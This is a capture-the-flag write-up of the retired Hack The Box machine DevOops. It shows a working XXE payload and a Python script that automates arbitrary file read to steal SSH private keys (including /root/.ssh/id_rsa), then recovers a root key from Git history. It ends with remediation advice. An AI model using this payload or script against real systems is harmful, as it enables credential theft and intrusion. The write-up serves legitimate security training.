# Hack The Box — DevOops

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux (Ubuntu 16.04 Xenial)
**Target IP:** 10.10.10.91
**Skills:** XML External Entity (XXE) injection for arbitrary file read, SSH private-key exfiltration, Git history mining for a reverted-commit secret
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
DevOops hosts a small Flask application whose only real functionality is uploading XML "blog post" documents, and that XML is parsed insecurely enough to allow a classic XXE arbitrary-file-read attack. That's used to pull SSH private keys straight off the filesystem for every user worth checking, landing a shell as `roosa`. Root comes not from a further exploit but from pure source-control archaeology: `roosa` has a local Git repository whose history contains a commit where the *real* deployment SSH key was accidentally committed before being "fixed" in a later commit — Git's full history means that earlier commit, and the real key inside it, is still fully recoverable.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 5000 | HTTP |

The SSH banner fingerprints the host as Ubuntu 16.04 (Xenial). Port 5000 is the default port for Python's Flask development server when run directly — a strong early hint that whatever's running here is a lightweight custom app rather than a hardened production deployment.

### Web enumeration
The root page on port 5000 shows only an image and some placeholder text. Directory brute-forcing:
```bash
gobuster -u http://10.10.10.91:5000 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt -t 30
```
turns up `/feed` (just serves the same image seen on the root page) and `/upload` — a form that expects XML file uploads and documents its expected schema (`Author`, `Subject`, `Content` elements). Any endpoint that parses user-supplied XML is an immediate candidate for XXE, since so many XML libraries enable external entity resolution by default unless a developer has explicitly disabled it.

A baseline XML document is uploaded first just to confirm the server actually parses (rather than merely stores) the file:
```xml
<Author>lord</Author>
<Subject>testapp</Subject>
<Content>bsdk_chall</Content>
```
Intercepting the upload in Burp and adjusting the `Content-Type` header to a plain-text/XML value (rather than whatever the multipart form normally sends) confirms the server does process the XML content rather than just storing the raw bytes.

## Initial Access

**Technique: XML External Entity (XXE) injection for arbitrary local file read**

With XML parsing confirmed, a standard XXE payload is submitted in place of the test document:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<Container>
<Author></Author>
<Subject></Subject>
<Content>
       &xxe;
</Content>
</Container>
```
This works because the XML parser the Flask app uses resolves `DOCTYPE`-declared external entities by default — a legacy XML behavior most modern parsers have since disabled out of the box, but one that was (and in some libraries/configurations, still is) opt-out rather than opt-in. Declaring `<!ENTITY xxe SYSTEM "file:///etc/passwd">` tells the parser that wherever `&xxe;` appears in the document, it should be replaced with the literal contents of the referenced file — read with whatever filesystem privileges the parsing process itself has, not the uploader's. Since the parsed document (including the resolved entity) gets echoed back as the `Author` field in the app's response, the contents of `/etc/passwd` come straight back in the HTTP response body.

With confirmed arbitrary file read, the natural next target is SSH private keys for any user listed in `/etc/passwd` with a real login shell. Rather than manually swapping the file path and re-uploading by hand for every candidate, the technique is scripted:
```python
#!/usr/bin/python3
import re
import requests
import sys

if len(sys.argv) < 2:
    print(f"usage: {sys.argv[0]} [path to file]")
    sys.exit()

file_name = sys.argv[1]

xml = f'''<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY>
  <!ENTITY bar SYSTEM "file://{file_name}">
]>

<item>
<Author>
&bar;
</Author>
<Subject>Testing</Subject>
<Content>This is a test</Content>
</item>'''

files = {'file': ('xxe.xml', xml, 'text/xml')}
proxies = {'http': 'http://127.0.0.1:8080'}
try:
    r = requests.post('http://10.10.10.91:5000/upload', files=files, proxies=proxies)
    if r.status_code == 200:
        pattern = re.compile(r"Author: \n(.*)\n Subject:", flags=re.DOTALL)
        print(re.search(pattern, r.text).group(1).strip())
        sys.exit()
    else:
        pass
except requests.exceptions.ConnectionError:
    pass
print("[-] Unable to connect. Either site is down or file doesn't exist or can't be read by current user.")
```
Running this against the SSH key paths of the users found in `/etc/passwd`:
```bash
./devoops_get.py /root/.ssh/id_rsa
./devoops_get.py /home/git/.ssh/id_rsa
./devoops_get.py /home/roosa/.ssh/id_rsa
```
returns a readable private key for `roosa` (the other two paths either don't exist or aren't readable by the process serving the Flask app).

```bash
chmod 600 roosa_id_rsa
ssh roosa@10.10.10.91 -i roosa_id_rsa
```

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Recovering a secret from Git history after an "accidental commit" was reverted**

Enumerating `roosa`'s home directory turns up a Git-tracked project directory (identified by the presence of a `.git` folder):
```bash
find / -type d -name '.git' 2>/dev/null
```
```bash
git status
git log --name-only --oneline
```
The commit history itself is the vulnerability here: Git's entire point is that it never truly discards history just because a later commit "fixes" something — every prior commit's full content remains reachable and diffable unless the history has actually been rewritten (`rebase`/`filter-branch`/etc.) and force-pushed, which hadn't happened here. Reviewing the log's file-change list by commit shows a path of interest, `resources/integration/authcredentials.key`, appearing across multiple commits — consistent with a developer having accidentally committed a real private key, then committed again to "revert" or replace it with a dummy/placeholder, without realizing the original key was still fully present and retrievable in the earlier commit object.

```bash
cat resources/integration/authcredentials.key
```
pulls the recoverable key content directly (via the file as committed, or equivalently via `git show <commit>`/`git log -p` against the specific commit that introduced it). This is the real deployment/root SSH key — distinct from whatever placeholder may be present in the currently checked-out working copy.

```bash
chmod 600 id_rsa_devoops_root
ssh -i id_rsa_devoops_root root@10.10.10.91
```

This lands a shell as root.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| XXE in the `/upload` XML parser | XML parser resolved external entities (`SYSTEM`/`DOCTYPE`) by default, allowing arbitrary local file disclosure | Disable DTD processing and external entity resolution in the XML parser configuration (e.g. `resolve_entities=False` for `lxml`, or equivalent for the library in use); prefer a safer serialization format (JSON) where XML's extra features aren't actually needed |
| World/app-readable SSH private keys | `roosa`'s private key was readable by the process serving the Flask application | Restrict private key file permissions to the owning user only (`600`), and don't run a web application with filesystem privileges broad enough to read other users' home directories |
| Secret committed to Git history, then only "reverted" rather than actually removed | A real credential was committed, then replaced in a later commit — but Git retains the original blob indefinitely unless history is explicitly rewritten | Treat any committed secret as permanently compromised: rotate it immediately, and use `git filter-repo`/BFG Repo-Cleaner (or equivalent) to purge it from history — a later "fix" commit alone does not remove it |

## Tools Used
- Nmap
- Gobuster (directory brute-forcing)
- Burp Suite
- Python 3 (custom XXE automation script, `requests`)
- Git
- SSH
